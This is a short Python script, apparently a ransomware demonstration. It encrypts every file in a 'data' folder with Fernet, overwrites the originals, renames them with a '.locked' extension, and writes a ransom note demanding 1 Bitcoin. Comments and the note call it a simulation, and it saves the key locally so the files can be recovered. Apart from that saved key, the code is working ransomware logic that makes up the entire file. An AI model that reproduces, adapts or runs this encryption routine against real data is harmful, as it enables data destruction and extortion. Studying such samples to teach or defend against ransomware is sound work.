from cryptography.fernet import Fernet
import os

# Generate encryption key (simulating attacker key)
key = Fernet.generate_key()
cipher = Fernet(key)

# Save key (ONLY for demo recovery — real attackers would NOT do this)
with open("key.key", "wb") as f:
    f.write(key)

folder = "data"

for filename in os.listdir(folder):
    file_path = os.path.join(folder, filename)

    if os.path.isfile(file_path):
        # Read file
        with open(file_path, "rb") as file:
            data = file.read()

        # Encrypt file
        encrypted_data = cipher.encrypt(data)

        # Write encrypted content
        with open(file_path, "wb") as file:
            file.write(encrypted_data)

        # Rename file to simulate ransomware
        os.rename(file_path, file_path + ".locked")

        print(f"Encrypted: {filename}")

# Create ransom note
with open("README.txt", "w", encoding="utf-8", newline="\n") as note:
    note.write(
        "⚠️ Your files have been encrypted!\n"
        "To recover your data, pay 1 Bitcoin.\n"
        "This is a simulation.\n"
    )

print("\nAll files encrypted. Ransom note created.")